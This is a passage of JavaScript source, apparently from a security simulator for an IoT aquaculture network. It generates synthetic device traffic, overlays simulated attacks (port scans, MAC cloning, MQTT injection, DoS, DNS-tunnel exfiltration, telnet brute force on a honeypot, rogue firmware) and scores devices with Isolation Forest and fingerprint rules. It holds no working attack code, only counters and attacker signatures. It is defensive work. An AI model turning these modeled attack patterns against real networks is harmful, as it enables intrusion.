    this._peta.set(pDecoy.id, pDecoy);
  }

  _daftarkan(def) {
    const prof = PROFIL[def.jenis];
    const pola = {
      intervalDtk: prof.intervalDtk, ukuranPaketB: prof.ukuranPaketB, protokol: [...prof.protokol],
      ppsRata: prof.pps, kbpsRata: prof.kbps,
    };
    const sidik = sidik12([def.mac, def.firmware.hash, def.topikIzin.pub.join(','), def.topikIzin.sub.join(','),
      pola.intervalDtk, pola.ukuranPaketB, pola.protokol.join(',')].join('|'));
    const p = {
      id: def.id, nama: def.nama, jenis: def.jenis, jenisLabel: LABEL_JENIS_PERANGKAT[def.jenis], kolamId: def.kolamId,
      ip: def.ip, mac: def.mac, vendor: def.vendor, hostname: def.hostname,
      firmware: { versi: def.firmware.versi, hash: def.firmware.hash, hashResmi: def.firmware.hash, cocok: true },
      mqttClientId: def.mqttClientId, topikIzin: { pub: [...def.topikIzin.pub], sub: [...def.topikIzin.sub] }, pola,
      dna: { sidik, sidikTeramati: sidik, sidikJaringan: def.sidikJaringan, kecocokan: 1, kecocokanJendela: 1, komponen: null },
      status: 'TERVERIFIKASI', skorPercaya: 98, skorAnomali: 0, online: true, terakhirTerlihat: null,
      rssiDbm: def.rssiDbm, terdaftar: true, vlan: VLAN.produksi, aclAktif: true, karantina: null,
      lalu: laluKosong(), riwayat: [], fitur: null, alasan: [], insidenId: null,
    };
    this.perangkat.push(p);
    this._peta.set(p.id, p);
    this._st.set(p.id, this._stateBaru(p, {
      mac: def.mac, fwHash: def.firmware.hash, sidikJaringan: def.sidikJaringan, port: [...prof.port], profil: prof,
    }));
    return p;
  }

  _stateBaru(p, ref) {
    return {
      rng: this.ctx.buatRng(`lalu-${p.id}`),
      ref, // referensi DNA terdaftar (null = tidak terdaftar)
      profil: ref ? ref.profil : PROFIL.asing,
      next: null, tPub: null, dev: 0.2, intervalAktual: null,
      onlineSebelum: null, sambungUlang: false,
      debounce: 0, bersih: 0, buktiT: -1e9, buktiNonFwT: -1e9,
      macTeramati: ref ? ref.mac : p.mac, fwTeramati: ref ? ref.fwHash : null, sidikTeramati: ref ? ref.sidikJaringan : null,
      kunciSidik: null, kecocokanEwma: ref ? 1 : 0, skorEwma: 0.42,
      cooldown: 0, aktifSebelum: null, bangunSampai: -1, antreanB: 0, flush: false, offlineSejak: null,
      serangan: null, insidenId: null, fitur: null, wTerakhir: null, diumumkan: false,
      geser: [], agregat: null, tenggangSampai: -1e9, mode: null,
    };
  }

  /** Cari perangkat dari id (string) atau nomor kolam (number / "2" / "kolam2"). */
  _cari(idAtauKolam) {
    if (idAtauKolam == null) return null;
    if (typeof idAtauKolam === 'number' || /^\d+$/.test(String(idAtauKolam))) {
      return this._peta.get(`esp32-kolam${Number(idAtauKolam)}`) || null;
    }
    const s = String(idAtauKolam);
    if (/^kolam\d+$/.test(s)) return this._peta.get(`esp32-${s}`) || null;
    return this._peta.get(s) || null;
  }

  // =========================================================
  // Loop utama
  // =========================================================
  /**
   * Dipanggil engine tiap langkah fisika (5 dtk).
   * info = { t, internetOnline, kolam:[objek kolam engine], limbahOnline, limbahAktif?, adaDo? }
   */
  langkah(dt, info = {}) {
    if (!(dt > 0)) return;
    const tAkhir = Number.isFinite(info?.t) ? info.t : this.ctx.waktu();
    if (info && typeof info.adaDo === 'boolean') this.opsi.adaDo = info.adaDo;
    this._akum += dt;
    if (this._akum + 1e-9 < JENDELA) return;
    const n = Math.floor((this._akum + 1e-9) / JENDELA);
    this._akum = Math.max(0, this._akum - n * JENDELA);
    for (let i = n - 1; i >= 0; i--) this._prosesJendela(tAkhir - i * JENDELA - this._akum, info || {});
  }

  _konteks(t, info) {
    const jam = ((((t % 86400) + 86400) % 86400) / 3600);
    const kolamOnline = new Map();
    for (const k of info.kolam || []) if (k && k.id != null) kolamOnline.set(k.id, k.online !== false);
    return {
      t, jam, internetOnline: info.internetOnline !== false, limbahOnline: info.limbahOnline !== false,
      limbahAktif: Boolean(info.limbahAktif), kolamOnline,
    };
  }

  _prosesJendela(t, info) {
    const kx = this._konteks(t, info);
    this._majukanSerangan(t);
    let ppsTotal = 0;
    let kbpsLan = 0;
    let diblokirJendela = 0;
    let anomaliMaks = 0;
    this._decoyJendela = 0;
    for (const p of this.perangkat) {
      if (p.jenis === 'decoy') continue;
      const st = this._st.get(p.id);
      if (!st) continue;
      const online = this._cekOnline(p, st, kx, t);
      if (p.jenis === 'node-kolam' || p.jenis === 'node-limbah') this._lwt(p, online, t);
      if (!online) {
        this._jendelaOffline(p, st, t);
        if (st.serangan && p.jenis === 'asing' && p.status === 'DIBLOKIR') diblokirJendela += 2 + Math.floor(4 * st.rng()); // asosiasi ulang ditolak AP
        continue;
      }
      const w = this._bangkitkan(p, st, t, kx);
      const h = this._evaluasi(p, st, t, w);
      ppsTotal += h.pps;
      kbpsLan += h.kbps;
      diblokirJendela += w.diblokir;
      if (DINILAI_AI.has(p.jenis) && h.s > anomaliMaks) anomaliMaks = h.s;
      if (st.insidenId && w.diblokir) {
        const ins = this._insidenMap.get(st.insidenId);
        if (ins) ins.paketDiblokir += w.diblokir;
      }
      // perangkat asing yang diblokir: observasi di sinkhole decoy lalu deauth
      if (p.jenis === 'asing' && p.status === 'DIBLOKIR' && p.online && p.karantina && t - p.karantina.sejakT >= DEAUTH_SETELAH_DTK) {
        this._deauth(p, st, t);
      }
    }
    this._jendelaDecoy(t);
    this._rapikanInsiden(t);
    // agregat
    const L = this.lalulintas;
    L.jendela++;
    L.ppsTotal = r1(aman(ppsTotal));
    L.kbpsLan = r2(aman(kbpsLan));
    L.mbpsLan = r4(aman(kbpsLan / 1000));
    L.paketDiblokir += diblokirJendela;
    L.linkMbps = r1(batas(65 + 3 * gauss(this.rng), 52, 72.2)); // (asumsi) laju PHY Wi-Fi 802.11n 1×1 20 MHz
    L.utilisasiPersen = r2(aman((100 * L.mbpsLan) / Math.max(1, L.linkMbps)));
    pushBatas(L.riwayat, { t, pps: L.ppsTotal, mbpsLan: L.mbpsLan, anomaliMaks: r3(anomaliMaks), diblokir: diblokirJendela }, MAKS.riwayatLalu);
  }

  _cekOnline(p, st, kx) {
    let online;
    switch (p.jenis) {
      case 'node-kolam': online = kx.kolamOnline.has(p.kolamId) ? kx.kolamOnline.get(p.kolamId) : true; break;
      case 'node-limbah': online = kx.limbahOnline; break;
      case 'asing': online = Boolean(p.online); break;
      default: online = true;
    }
    if (st.onlineSebelum === false && online) st.sambungUlang = true;
    st.onlineSebelum = online;
    return online;
  }

  _jendelaOffline(p, st, t) {
    p.online = false;
    p.lalu = laluKosong();
    p.skorAnomali = 0;
    st.debounce = 0;
    st.geser.length = 0; // jendela geser dikosongkan; diisi ulang setelah sesi baru
    if (p.status !== 'TERISOLASI' && p.status !== 'DIBLOKIR' && p.jenis !== 'asing') p.status = 'OFFLINE';
    pushBatas(p.riwayat, { t, skor: 0, pps: 0 }, MAKS.riwayatPerangkat);
  }

  // =========================================================
  // Generator lalu lintas per jendela (normal + overlay serangan)
  // =========================================================
  _mulaiAliran(st, t0, sambungUlang) {
    const r = st.rng;
    st.next = {
      sensor: t0 + (sambungUlang ? 1 + 2 * r() : 30 * r()),
      hb: t0 + 10 * r(),
      ntp: t0 + 3600 * r(),
      telemetri: t0 + 10 * r(),
      push: t0 + r(),
      poll: t0 + 10 * r(),
      ping: t0 + 25 * r(),
      sync: t0 + 60 * r(),
      wsk: t0 + 30 * r(),
      dns: t0 + 300 * r(),
    };
    st.tPub = null;
  }

  _bangkitkan(p, st, t, kx) {
    const w = jendelaKosong();
    const t0 = t - JENDELA;
    if (!st.next) this._mulaiAliran(st, t0, false);
    const s = st.serangan;
    const sx = s ? this._stSerangan.get(s.id) : null;
    const u = s ? t - s.mulaiT : 0;
    let diam = false;
    if (s && s.jenis === 'firmwareTidakSah' && p.id === s.targetId) {
      if (u <= 10) diam = true; // reboot setelah OTA tidak sah
      else if (!sx.fwDitanam) {
        sx.fwDitanam = true;
        st.fwTeramati = sx.hashJahat;
        p.firmware.hash = sx.hashJahat;
        p.firmware.cocok = false;
        st.intervalAktual = 12; // implan publish lebih sering
        st.sambungUlang = true;
      }
    }
    if (diam) {
      w.jahat = true;
      st.next = null; // aliran dimulai ulang setelah reboot
    } else {
      if (st.sambungUlang) {
        this._mulaiAliran(st, t0, true);
        this._burstSambung(p, st, w);
        st.sambungUlang = false;
        st.tenggangSampai = t + TENGGANG_DTK; // sesi MQTT baru: AI menunggu jendela geser terisi
      }
      if (!st.next) this._mulaiAliran(st, t0, true);
      switch (p.jenis) {
        case 'node-kolam': this._trafikNodeKolam(p, st, w, t, kx); break;
        case 'node-limbah': this._trafikNodeLimbah(p, st, w, t, kx); break;
        case 'klien': this._trafikKlien(p, st, w, t0, t, kx); break;
        case 'gateway': this._trafikGateway(p, st, w, t0, t, kx); break;
        case 'asing': this._trafikAsing(p, st, w); break;
        default: break;
      }
    }
    if (s && sx) this._overlaySerangan(s, sx, p, st, w, t, u);
    const terkarantina = p.status === 'TERISOLASI' || p.status === 'DIBLOKIR';
    w.diblokir = terkarantina ? Math.max(w.ditolak, w.paketJahat) : w.ditolak;
    return w;
  }

  /** Catat publish periodik untuk fitur deviasi interval (EWMA). */
  _catatPublish(st, te, nominal) {
    if (st.tPub != null) {
      const dev = Math.abs(te - st.tPub - nominal);
      st.dev = 0.5 * st.dev + 0.5 * Math.min(dev, 600);
    }
    st.tPub = te;
  }

  _burstSambung(p, st, w) {
    if (p.jenis === 'node-kolam' || p.jenis === 'node-limbah') {
      kirim(w, 10, 4600, PORT_BROKER, IP_GATEWAY); // TLS handshake + CONNECT + SUBSCRIBE
      kirim(w, 2, 170, 53, IP_GATEWAY);
      kirim(w, 2, 180, 123, IP_GATEWAY);
      w.opsMqtt += 2;
    }
  }

  _trafikNodeKolam(p, st, w, t, kx) {
    const r = st.rng;
    const nominal = p.pola.intervalDtk;
    const interval = st.intervalAktual || nominal;
    while (st.next.sensor <= t) {
      const te = st.next.sensor;
      this._catatPublish(st, te, nominal);
      kirim(w, 3, 330 + 20 * gauss(r) + 129, PORT_BROKER, IP_GATEWAY); // PUBLISH sensor + PUBACK + ACK
      w.opsMqtt++;
      st.next.sensor = te + Math.max(1, interval + 0.25 * gauss(r) + (r() < 0.01 ? 0.3 + 0.9 * r() : 0)); // jitter timer + retry Wi-Fi (asumsi)
    }
    while (st.next.hb <= t) {
      kirim(w, 3, 150 + 8 * gauss(r) + 129, PORT_BROKER, IP_GATEWAY); // heartbeat status
      w.opsMqtt++;
      st.next.hb += Math.max(1, 10 + 0.1 * gauss(r));
    }
    while (st.next.ntp <= t) {
      kirim(w, 2, 180, 123, IP_GATEWAY);
      st.next.ntp += 3600 + 5 * gauss(r);
    }
    const nCmd = poisson(r, dekatJamPakan(kx.jam) ? 0.25 : 0.03);
    if (nCmd) { kirim(w, 3 * nCmd, nCmd * 309, PORT_BROKER, IP_GATEWAY); w.opsMqtt += nCmd; }
    if (r() < 0.06) { const k = r() < 0.4 ? 2 : 1; kirim(w, k, 66 * k, PORT_BROKER, IP_GATEWAY); } // retransmisi Wi-Fi
  }

  _trafikNodeLimbah(p, st, w, t, kx) {
    const r = st.rng;
    const nominal = kx.limbahAktif ? 5 : p.pola.intervalDtk; // mode proses: waterflow dikirim tiap 5 dtk
    if (kx.limbahAktif !== st.aktifSebelum) { // ganti mode → interval baru, jangan dihitung sebagai deviasi
      if (st.aktifSebelum !== null) st.tenggangSampai = t + TENGGANG_DTK;
      st.aktifSebelum = kx.limbahAktif;
      st.mode = kx.limbahAktif ? 'proses' : 'siaga';
      st.tPub = null;
    }
    while (st.next.telemetri <= t) {
      const te = st.next.telemetri;
      this._catatPublish(st, te, nominal);
      kirim(w, 3, 260 + 15 * gauss(r) + 129, PORT_BROKER, IP_GATEWAY);
      w.opsMqtt++;
      st.next.telemetri = te + Math.max(1, nominal + 0.15 * gauss(r) + (r() < 0.01 ? 0.3 + 0.9 * r() : 0));
    }
    while (st.next.ntp <= t) { kirim(w, 2, 180, 123, IP_GATEWAY); st.next.ntp += 3600 + 5 * gauss(r); }
    const nCmd = poisson(r, kx.limbahAktif ? 0.12 : 0.02);
    if (nCmd) { kirim(w, 3 * nCmd, nCmd * 300, PORT_BROKER, IP_GATEWAY); w.opsMqtt += nCmd; }
    if (r() < 0.05) kirim(w, 1, 66, PORT_BROKER, IP_GATEWAY);
  }

  _trafikKlien(p, st, w, t0, t, kx) {
    const r = st.rng;
    const siang = kx.jam >= 5 && kx.jam < 22;
    if (!siang && st.bangunSampai < t && r() < 0.004) st.bangunSampai = t + 60 + 120 * r(); // operator cek tablet malam hari
    const aktif = siang || st.bangunSampai >= t;
    if (aktif !== st.aktifSebelum) {
      if (aktif && st.aktifSebelum !== null) {
        const n = 20 + Math.floor(12 * r()); // sambung ulang WebSocket + sinkron penuh status
        kirim(w, n, n * (900 + 300 * r()), PORT_DASHBOARD, IP_GATEWAY);
      }
      if (st.aktifSebelum !== null) st.tenggangSampai = t + TENGGANG_DTK; // ganti mode layar
      st.aktifSebelum = aktif;
      st.mode = aktif ? 'aktif' : 'idle';
      st.tPub = null;
      st.next.push = t0 + r();
      st.next.ping = t0 + 25 * r();
    }
    if (aktif) {
      while (st.next.push <= t) {
        const te = st.next.push;
        this._catatPublish(st, te, 1);
        kirim(w, 2, 650 + 120 * gauss(r) + 54, PORT_DASHBOARD, IP_GATEWAY); // frame WS 1 Hz + ACK
        st.next.push = te + Math.max(0.2, 1 + 0.05 * gauss(r));
      }
      while (st.next.poll <= t) {
        kirim(w, 4, 1600 + 150 * gauss(r), PORT_DASHBOARD, IP_GATEWAY); // REST polling ringkasan
        st.next.poll += Math.max(1, 10 + 0.3 * gauss(r));
      }
      if (st.cooldown > 0) st.cooldown--;
      else if (r() < 0.04) { // operator membuka grafik/riwayat
        const n = 18 + Math.floor(40 * r());
        kirim(w, n, n * (700 + 400 * r()), PORT_DASHBOARD, IP_GATEWAY);
        st.cooldown = 3;
      }
    } else {
      while (st.next.ping <= t) {
        const te = st.next.ping;
        this._catatPublish(st, te, 25);
        kirim(w, 2, 124, PORT_DASHBOARD, IP_GATEWAY); // ping/pong WebSocket saat layar mati
        st.next.ping = te + Math.max(1, 25 + 0.2 * gauss(r));
      }
    }
    if (r() < 0.01) kirim(w, 2, 180, 53, IP_GATEWAY);
  }

  _trafikGateway(p, st, w, t0, t, kx) {
    const r = st.rng;
    st.mode = kx.internetOnline ? 'online' : 'offline';
    if (!kx.internetOnline) {
      if (st.offlineSejak == null) st.offlineSejak = t0;
      while (st.next.sync <= t) { st.antreanB += Math.max(2000, 7000 + 900 * gauss(r)); st.next.sync += 60; } // batch tertahan → antrean
      st.flush = false;
    } else {
      if (st.offlineSejak != null) { st.offlineSejak = null; st.flush = st.antreanB > 0; }
      while (st.next.sync <= t) {
        const te = st.next.sync;
        this._catatPublish(st, te, 60);
        kirim(w, 12 + Math.floor(4 * r()), 7000 + 900 * gauss(r), 443, IP_CLOUD); // sinkron batch HTTPS ke cloud
        st.next.sync = te + Math.max(10, 60 + 0.4 * gauss(r));
      }
      while (st.next.wsk <= t) { kirim(w, 2, 160, 443, IP_CLOUD); st.next.wsk += 30; } // keepalive WSS cloud
      if (st.flush) {
        const b = Math.min(st.antreanB, 60000); // (asumsi) maks 60 KB per jendela agar LAN tidak tersendat
        const n = Math.ceil(b / 1350);
        kirim(w, n + Math.ceil(n / 2), b + Math.ceil(n / 2) * 54, 443, IP_CLOUD);
        st.antreanB -= b;
        if (st.antreanB <= 0) { st.antreanB = 0; st.flush = false; }
      }
      while (st.next.ntp <= t) { kirim(w, 2, 180, 123, IP_NTP_HULU); st.next.ntp += 3600; }
      while (st.next.dns <= t) { kirim(w, 2, 190, 53, IP_DNS_HULU); st.next.dns += Math.max(30, 300 + 30 * gauss(r)); }
    }
    if (r() < 0.15) kirim(w, 1, 60, null, MAC_SIAR); // ARP/DHCP rumah tangga LAN
  }

  _trafikAsing(p, st, w) {
    const r = st.rng;
    const n = poisson(r, 1.2);
    if (n) kirim(w, n, n * 190, 5353, IP_MDNS); // celoteh mDNS/SSDP perangkat umum
  }

  _overlaySerangan(s, sx, p, st, w, t, u) {
    const r = sx.rng;
    switch (s.jenis) {
      case 'portScan': {
        if (u <= 10) { this._trafikGabung(w); break; }
        if (u > 130) break;
        const n = Math.round((150 + 270 * r()) * JENDELA);
        w.paket += n;
        w.byte += n * (58 + 8 * r());
        w.paketJahat += n;
        w.portEkstra += Math.round(60 + 160 * r());
        w.tujuanEkstra += Math.round(8 + 24 * r());
        w.jahat = true;
        if (!sx.decoyDisentuh) {
          // host yang menjawab ARP (termasuk umpan .99) dipindai lebih dulu
          sx.decoyDisentuh = true;
          for (const port of [23, 8080, 1884]) this._sentuhDecoy(w, port, t, p);
          this._tangkap(s, p, t, 23, null, 'SYN scan → banner grab telnetd');
          this._tangkap(s, p, t, 8080, null, 'GET / HTTP/1.1 — User-Agent: Nmap Scripting Engine');
          this._tangkap(s, p, t, 1884, null, 'CONNECT anonim (clientId "mqtt-probe") → SUBSCRIBE #');
        } else if (r() < 0.2) {
          this._sentuhDecoy(w, pilih(r, [23, 8080, 1884]), t, p);
        }
        break;
      }
      case 'perangkatAsing': {
        if (u <= 5) {
          kirimJahat(w, 4, 1350, 67, IP_GATEWAY); // DHCP REQUEST dgn MAC kloning (sidik Linux)
          kirimJahat(w, 3, 180, null, MAC_SIAR); // ARP gratuitous → konflik dengan node asli
          kirimJahat(w, 2, 220, 5353, IP_MDNS);
          if (!sx.konflikDicatat) {
            sx.konflikDicatat = true;
            this.ctx.log('peringatan', `Konflik ARP: MAC ${p.mac} muncul ganda (${p.ip}) — node asli tetap terikat sertifikat klien terdaftar.`, 'keamanan');
          }
          break;
        }
        if (u > 100) break;
        const k = 1 + Math.floor(3 * r());
        kirimJahat(w, 7 * k, k * 1250, PORT_BROKER, IP_GATEWAY); // TLS gagal: tanpa sertifikat klien sah
        w.gagalAuth += k;
        w.ditolak += 7 * k;
        if (r() < 0.6) kirimJahat(w, 3, 210, 22, IP_GATEWAY);
        if (r() < 0.5) kirimJahat(w, 4, 520, 80, IP_GATEWAY);
        break;
      }
      case 'injeksiMqtt': {
        if (u <= 5) { kirimJahat(w, 6, 2100, PORT_BROKER, IP_GATEWAY); w.opsMqtt++; break; } // sesi diambil alih
        if (u > 110) break;
        const k = 2 + Math.floor(5 * r());
        const topik = pilih(r, sx.topikSasaran);
        const payload = pilih(r, sx.payload);
        kirimJahat(w, 2 * k, k * 315, PORT_BROKER, IP_GATEWAY);
        w.opsMqtt += k;
        w.acl += k;
        w.ditolak += k;
        w.aclContoh = `publish ${topik} ${JSON.stringify(payload)}`;
        if (r() < 0.35) {
          kirimJahat(w, 2, 160, PORT_BROKER, IP_GATEWAY);
          w.opsMqtt++;
          w.acl++;
          w.ditolak++;
        }
        if (t - sx.tLogMqtt >= 15) {
          sx.tLogMqtt = t;
          this.ctx.mqtt(topik, `${p.mqttClientId}→broker (DITOLAK ACL)`, payload, false);
        }
        break;
      }
      case 'banjirDos': {
        if (u > 100) break;
        const n = Math.round((u <= 5 ? 40 + 50 * r() : 700 + 800 * r()) * JENDELA);
        w.paket += n;
        w.byte += n * (70 + 40 * r());
        w.paketJahat += n;
        w.jahat = true;
        if (!w.portList.includes(PORT_BROKER)) w.portList.push(PORT_BROKER);
        if (!w.tujuanList.includes(IP_GATEWAY)) w.tujuanList.push(IP_GATEWAY);
        w.ditolak += Math.round(n * 0.55); // (asumsi) rate limiter broker membuang ±55% sebelum isolasi
        break;
      }
      case 'eksfiltrasi': {
        if (u <= 5) { kirimJahat(w, 4, 600, 53, IP_GATEWAY); break; } // kueri DNS domain mencurigakan
        if (u > 140) break;
        const [ip1, ip2, ip3] = JARINGAN.IP_LUAR_CONTOH;
        const k1 = 3 + Math.floor(4 * r());
        const k2 = 2 + Math.floor(3 * r());
        const k3 = 2 + Math.floor(5 * r());
        kirimJahat(w, k1, k1 * 60, 8883, ip1);
        kirimJahat(w, k2, k2 * 60, 443, ip2);
        kirimJahat(w, k3, k3 * 240, 53, ip3); // tunneling DNS langsung ke resolver publik
        w.luar += k1 + k2 + k3;
        w.luarContoh = [`${ip1}:8883`, `${ip2}:443`, `${ip3}:53`];
        w.ditolak += k1 + k2 + k3; // firewall egress default-deny
        break;
      }
      case 'bruteForceDecoy': {
        if (u <= 10) { this._trafikGabung(w); break; }
        if (u > 140) break;
        const k = 1 + (r() < 0.6 ? 1 : 0);
        for (let i = 0; i < k; i++) {
          if (!sx.loginSukses) {
            const kred = KREDENSIAL_UMUM[sx.iKred % KREDENSIAL_UMUM.length];
            sx.iKred++;
            kirimJahat(w, 10, 640 + 60 * r(), 23, IP_DECOY);
            if (sx.iKred === 7) { // umpan berpura-pura menerima login untuk merekam perintah penyerang
              sx.loginSukses = true;
              sx.kredSukses = kred;
              this._tangkap(s, p, t, 23, kred, 'login diterima (shell palsu umpan)');
            } else {
              w.gagalAuth++;
              this._tangkap(s, p, t, 23, kred, null);
            }
          } else {
            const cmd = PERINTAH_PENYERANG[sx.iCmd % PERINTAH_PENYERANG.length];
            sx.iCmd++;
            kirimJahat(w, 4, 300 + 100 * r(), 23, IP_DECOY);
            this._tangkap(s, p, t, 23, sx.kredSukses, cmd);
            if (sx.iCmd >= PERINTAH_PENYERANG.length) sx.loginSukses = false; // bot lanjut mencoba kredensial lain
          }
        }
        this._sentuhDecoy(w, 23, t, p);
        break;
      }
      case 'firmwareTidakSah': {
        if (u <= 10 || u > 140) break;
        kirimJahat(w, 2, 2 * 520, PORT_BROKER, IP_GATEWAY); // payload membengkak (data tambahan implan)
        w.opsMqtt++;
        if (r() < 0.5) kirimJahat(w, 2, 2 * 210, 5353, IP_MDNS); // iklan layanan telnet tersembunyi
        break;
      }
      default: break;
    }
  }

  _trafikGabung(w) {
    kirim(w, 4, 1300, 67, IP_GATEWAY); // DHCP
    kirim(w, 3, 180, null, MAC_SIAR); // ARP
    kirim(w, 2, 240, 5353, IP_MDNS); // mDNS
  }

  _sentuhDecoy(w, port, t, p) {
    const L = this.decoy.layanan.find((l) => l.port === port);
    if (!L) return;
    L.sentuhan++;
    L.terakhirT = t;
    this.decoy.totalSentuhan++;
    if (!this.decoy.penyerangUnik.includes(p.ip)) this.decoy.penyerangUnik.push(p.ip);
    w.decoy++;
    if (!w.decoyLayanan.includes(`${L.nama}/${port}`)) w.decoyLayanan.push(`${L.nama}/${port}`);
    if (!w.tujuanList.includes(IP_DECOY)) w.tujuanList.push(IP_DECOY);
    if (!w.portList.includes(port)) w.portList.push(port);
    this._decoyJendela += 1;
  }

  _tangkap(s, p, t, port, kredensial, perintah) {
    const L = this.decoy.layanan.find((l) => l.port === port);
    const e = {
      id: `TKP-${pad(++this._n.tangkapan, 4)}`, t, ipSumber: p.ip, macSumber: p.mac, perangkatId: p.id,
      layanan: L ? L.nama : String(port), port, kredensial: kredensial ?? null, perintah: perintah ?? null,
      insidenId: p.insidenId ?? null, setelahBlokir: p.status === 'DIBLOKIR', seranganId: s ? s.id : null,
    };
    this.decoy.tangkapan.unshift(e);
    if (this.decoy.tangkapan.length > MAKS.tangkapan) this.decoy.tangkapan.pop();
    if (kredensial && perintah && perintah.startsWith('login')) {
      this.ctx.mqtt('tambak/keamanan/decoy', 'decoy→gateway', { ip: p.ip, layanan: e.layanan, kredensial, catatan: 'sesi umpan direkam' }, false);
    }
    return e;
  }

  _jendelaDecoy(t) {
    const p = this._peta.get('decoy-umpan');
    if (!p) return;
    const paket = this._decoyJendela * 10;
    p.lalu = { ...laluKosong(), paket, pps: r2(paket / JENDELA), byte: paket * 70, kbps: r2((paket * 70 * 8) / 1000 / JENDELA) };
    if (this._decoyJendela) p.terakhirTerlihat = t;
    pushBatas(p.riwayat, { t, skor: 0, pps: p.lalu.pps }, MAKS.riwayatPerangkat);
  }

  // =========================================================
  // Fitur, AI, Device DNA, aturan & keputusan
  // =========================================================
  /** Profil perilaku sesuai mode operasi perangkat saat ini. */
  _profilEfektif(p, st) {
    switch (p.jenis) {
      case 'gateway':
        if (st.mode === 'offline') return PROFIL_MODE['gateway-offline'];
        return st.flush ? PROFIL_MODE['gateway-flush'] : st.profil;
      case 'node-limbah': return st.mode === 'proses' ? PROFIL_MODE['node-limbah-proses'] : st.profil;
      case 'klien': return st.mode === 'idle' ? PROFIL_MODE['klien-idle'] : st.profil;
      default: return st.profil;
    }
  }

  /** Masukkan ringkasan jendela 5 dtk ke jendela geser 30 dtk lalu hitung agregatnya. */
  _geser(st, w) {
    const g = st.geser;
    g.push({
      paket: w.paket, byte: w.byte, port: w.portList, tujuan: w.tujuanList, portEkstra: w.portEkstra,
      tujuanEkstra: w.tujuanEkstra, gagalAuth: w.gagalAuth, acl: w.acl, luar: w.luar,
    });
    if (g.length > PANJANG_GESER) g.shift();
    let paket = 0, byte = 0, portEkstra = 0, tujuanEkstra = 0, gagalAuth = 0, acl = 0, luar = 0;
    const port = [];
    const tujuan = [];
    for (const e of g) {
      paket += e.paket; byte += e.byte; portEkstra += e.portEkstra; tujuanEkstra += e.tujuanEkstra;
      gagalAuth += e.gagalAuth; acl += e.acl; luar += e.luar;
      for (const v of e.port) if (!port.includes(v)) port.push(v);
      for (const v of e.tujuan) if (!tujuan.includes(v)) tujuan.push(v);
    }
    const durasi = g.length * JENDELA;
    st.agregat = {
      durasiDtk: durasi, paket, byte, pps: paket / durasi, kbps: (byte * 8) / 1000 / durasi, bpp: paket ? byte / paket : 0,
      portUnik: port.length + portEkstra, tujuanUnik: tujuan.length + tujuanEkstra, gagalAuth, acl, luar,
    };
    return st.agregat;
  }

  /**
   * 9 fitur AI (urutan NAMA_FITUR_ANOMALI), dibulatkan 3 desimal:
   *  volume (pps, kbps, byte/paket) & penghitung keamanan (gagal auth, ACL, IP publik) = agregat jendela geser 30 dtk;
   *  port & tujuan unik = jendela 5 dtk terakhir (lonjakan sesaat yang wajar, mis. NTP per jam, diredam debounce);
   *  deviasi interval publish = EWMA |Δt − interval profil|.
   */
  _hitungFitur(p, st, w = st.wTerakhir) {
    const a = st.agregat || { pps: 0, kbps: 0, bpp: 0, paket: 0, gagalAuth: 0, acl: 0, luar: 0 };
    const prof = this._profilEfektif(p, st);
    const portUnik = w ? w.portList.length + w.portEkstra : 0;
    const tujuanUnik = w ? w.tujuanList.length + w.tujuanEkstra : 0;
    return [
      r3(Math.log2((a.pps + 0.05) / (prof.pps + 0.05))),
      r3(Math.log2((a.kbps + 0.05) / (prof.kbps + 0.05))),
      a.paket > 0 ? r3(Math.log2(a.bpp / prof.ukuranPaketB)) : 0,
      r3(Math.log2(1 + portUnik)),
      r3(Math.log2(1 + tujuanUnik)),
      r3(Math.log2(1 + a.gagalAuth)),
      r3(Math.log2(1 + a.acl)),
      r3(Math.log2(1 + a.luar)),
      r3(Math.log2(1 + st.dev)),
    ].map((v) => aman(v));
  }

  _evaluasi(p, st, t, w) {
    const pps = w.paket / JENDELA;
    const kbps = (w.byte * 8) / 1000 / JENDELA;
    this._geser(st, w);
    const x = this._hitungFitur(p, st, w);
    st.fitur = x;
    st.wTerakhir = w;
    const ambang = this.opsi.ambangAnomali;
    // Isolation Forest memprofilkan perangkat IoT (node ESP32) & perangkat tak dikenal. Gateway (penegak kebijakan)
    // dan tablet operator (lalu lintas interaktif manusia) diawasi Device DNA + aturan transparan.
    const pakaiAi = Boolean(this.model) && DINILAI_AI.has(p.jenis);
    const s = pakaiAi ? aman(skorIsolationForest(this.model, x, { batasCepat: ambang - 0.08 })) : 0;
    const dna = this._hitungDna(p, st, w, x);
    const aturan = this._aturan(p, st, w, dna, x);
    const tenggang = t < st.tenggangSampai;
    const diAtasAmbang = pakaiAi && !tenggang && s >= ambang;
    st.debounce = diAtasAmbang ? st.debounce + 1 : 0;
    const pemicuAi = pakaiAi && st.debounce >= JARINGAN.DEBOUNCE_JENDELA;
    if (aturan.length || diAtasAmbang) st.buktiT = t;
    if (diAtasAmbang || aturan.some((a) => a.kode !== 'FIRMWARE')) st.buktiNonFwT = t;

    // ---- status publik ----
    p.online = true;
    if (w.paket > 0) p.terakhirTerlihat = t;
    p.lalu = {
      pps: r2(pps), kbps: r2(kbps), bytePerPaket: w.paket ? Math.round(w.byte / w.paket) : 0, paket: w.paket,
      byte: Math.round(w.byte), portUnik: w.portList.length + w.portEkstra, tujuanUnik: w.tujuanList.length + w.tujuanEkstra,
      gagalAuth: w.gagalAuth, pelanggaranAcl: w.acl, koneksiLuar: w.luar, deviasiIntervalDtk: r1(st.dev), diblokir: w.diblokir,
    };
    p.skorAnomali = r3(s);
    p.fitur = x;
    st.skorEwma = 0.7 * st.skorEwma + 0.3 * s;
    st.kecocokanEwma = dna.komponen ? 0.7 * st.kecocokanEwma + 0.3 * dna.mentah : 0;
    p.dna.kecocokan = r3(st.kecocokanEwma);
    p.dna.kecocokanJendela = r3(dna.mentah);
    p.dna.komponen = dna.komponen;
    this._perbaruiSidikTeramati(p, st);
    if (p.rssiDbm != null) p.rssiDbm = Math.round(batas(p.rssiDbm + 0.6 * gauss(st.rng), -80, -45));
    const alasan = aturan.map((a) => a.teks);
    if (diAtasAmbang) alasan.push(`Skor Isolation Forest ${fmt(s, 2)} ≥ ambang ${fmt(ambang, 2)} (${st.debounce} jendela berturut-turut)`);
    p.alasan = alasan;
    pushBatas(p.riwayat, { t, skor: p.skorAnomali, pps: r2(pps) }, MAKS.riwayatPerangkat);

    if (p.jenis === 'asing' && !st.diumumkan && !p.macKloning) this._umumkanPerangkatBaru(p, st);
    if (aturan.length || pemicuAi) this._tangani(p, st, t, w, x, s, aturan, pemicuAi);
    this._perbaruiStatus(p, st, s, dna, aturan.length > 0 || pemicuAi);
    this._perbaruiPercaya(p, st);
    if (this.opsi.pengamat) {
